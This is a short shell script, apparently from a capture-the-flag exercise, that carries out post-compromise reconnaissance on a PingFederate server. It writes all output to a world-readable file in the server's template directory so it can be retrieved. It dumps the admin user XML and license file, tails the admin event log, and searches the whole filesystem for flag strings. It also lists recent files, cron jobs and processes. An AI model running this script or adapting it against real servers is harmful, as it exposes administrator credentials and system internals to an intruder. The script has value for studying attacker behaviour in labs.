#!/bin/sh
OUT=/opt/out/instance/server/default/conf/template/clfT.out
exec > $OUT 2>&1
chmod 644 $OUT
echo "RUN $(date +%s)"
echo "=== admin-user.xml ==="
cat /opt/out/instance/server/default/data/pingfederate-admin-user.xml 2>&1
echo
echo "=== license file ==="
cat /opt/staging/instance/server/default/conf/pingfederate.lic 2>&1 | head -30
echo
echo "=== instance dir with Aug/Nov dates (post-stock) ==="
find /opt/out/instance -newer /opt/out/instance/server/default/data/pingfederate-system-keys.xml -type f 2>/dev/null | head -20
echo
echo "=== admin-event-detail log recent ==="
tail -20 /opt/out/instance/log/admin-event-detail.log 2>&1
echo
echo "=== any file with CLF word (literal, across /) ==="
grep -rlF "CLF" / 2>/dev/null | head -20
echo
echo "=== deeper flag search - any pattern bracket/brace ==="
grep -rhoE "CLF[\\{_][^}\" ,]{4,40}" /opt /etc /var 2>/dev/null | sort -u
echo
echo "=== crontab/scheduled tasks ==="
crontab -l 2>&1
ls -la /etc/cron* 2>&1 | head -10
echo
echo "=== running processes ==="
ps aux 2>&1 | head -20
